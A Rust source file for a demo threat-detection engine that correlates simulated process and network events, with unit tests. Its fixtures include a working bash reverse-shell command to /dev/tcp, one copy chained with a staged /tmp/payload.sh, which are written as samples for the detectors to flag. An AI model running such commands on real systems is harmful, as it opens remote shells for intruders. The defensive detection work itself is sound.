mod alerts;
mod correlation;
mod rules;

use alerts::SecurityEvent;
use chrono::{Duration, Utc};
use correlation::DetectionEngine;

fn main() {
    println!("=== PROJECT AEGIS Threat Detection Engine Demo ===\n");

    let mut engine = DetectionEngine::new(5, 10);
    let now = Utc::now();

    let simulated_stream = vec![
        // 1. Benign activity (should NOT trigger alerts)
        SecurityEvent::ProcessStarted {
            timestamp: now,
            pid: 2101,
            ppid: 1800,
            uid: 1000,
            name: "ls".into(),
            cmdline: "ls -la /home/ubuntu".into(),
        },
        // 2. Malware staged in /tmp + reverse shell (triggers AEGIS-001 & AEGIS-002)
        SecurityEvent::ProcessStarted {
            timestamp: now + Duration::seconds(1),
            pid: 2105,
            ppid: 2100,
            uid: 1000,
            name: "bash".into(),
            cmdline: "bash -c '/tmp/payload.sh && bash -i >& /dev/tcp/198.51.100.42/4444 0>&1'".into(),
        },
        // 3. Five rapid outbound connections within 4 seconds (triggers AEGIS-003)
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(2),
            local_addr: "10.97.0.126:50101".into(),
            remote_addr: "203.0.113.10:443".into(),
            state: "ESTABLISHED".into(),
            uid: 1000,
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(3),
            local_addr: "10.97.0.126:50102".into(),
            remote_addr: "203.0.113.11:443".into(),
            state: "ESTABLISHED".into(),
            uid: 1000,
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(4),
            local_addr: "10.97.0.126:50103".into(),
            remote_addr: "203.0.113.12:8080".into(),
            state: "SYN_SENT".into(),
            uid: 1000,
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(5),
            local_addr: "10.97.0.126:50104".into(),
            remote_addr: "203.0.113.13:8443".into(),
            state: "SYN_SENT".into(),
            uid: 1000,
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(6),
            local_addr: "10.97.0.126:50105".into(),
            remote_addr: "203.0.113.14:9001".into(),
            state: "ESTABLISHED".into(),
            uid: 1000,
        },
    ];

    for event in simulated_stream {
        for alert in engine.process_event(event) {
            println!("{}", serde_json::to_string_pretty(&alert).unwrap());
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use alerts::Severity;

    #[test]
    fn detects_reverse_shell() {
        let mut engine = DetectionEngine::new(5, 10);
        let alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: Utc::now(),
            pid: 999,
            ppid: 1,
            uid: 1000,
            name: "bash".into(),
            cmdline: "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1".into(),
        });
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].rule_id, "AEGIS-002");
        assert_eq!(alerts[0].severity, Severity::Critical);
    }

    #[test]
    fn correlates_outbound_burst() {
        let mut engine = DetectionEngine::new(3, 10);
        let base = Utc::now();
        for i in 0..2 {
            let res = engine.process_event(SecurityEvent::NetworkConnectionOpened {
                timestamp: base + Duration::seconds(i),
                local_addr: "10.0.0.2:40000".into(),
                remote_addr: format!("198.51.100.{}:443", i + 1),
                state: "ESTABLISHED".into(),
                uid: 1000,
            });
            assert!(res.is_empty());
        }
        let alerts = engine.process_event(SecurityEvent::NetworkConnectionOpened {
            timestamp: base + Duration::seconds(2),
            local_addr: "10.0.0.2:40002".into(),
            remote_addr: "198.51.100.3:443".into(),
            state: "ESTABLISHED".into(),
            uid: 1000,
        });
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].rule_id, "AEGIS-003");
        assert_eq!(alerts[0].evidence.len(), 3);
    }
}
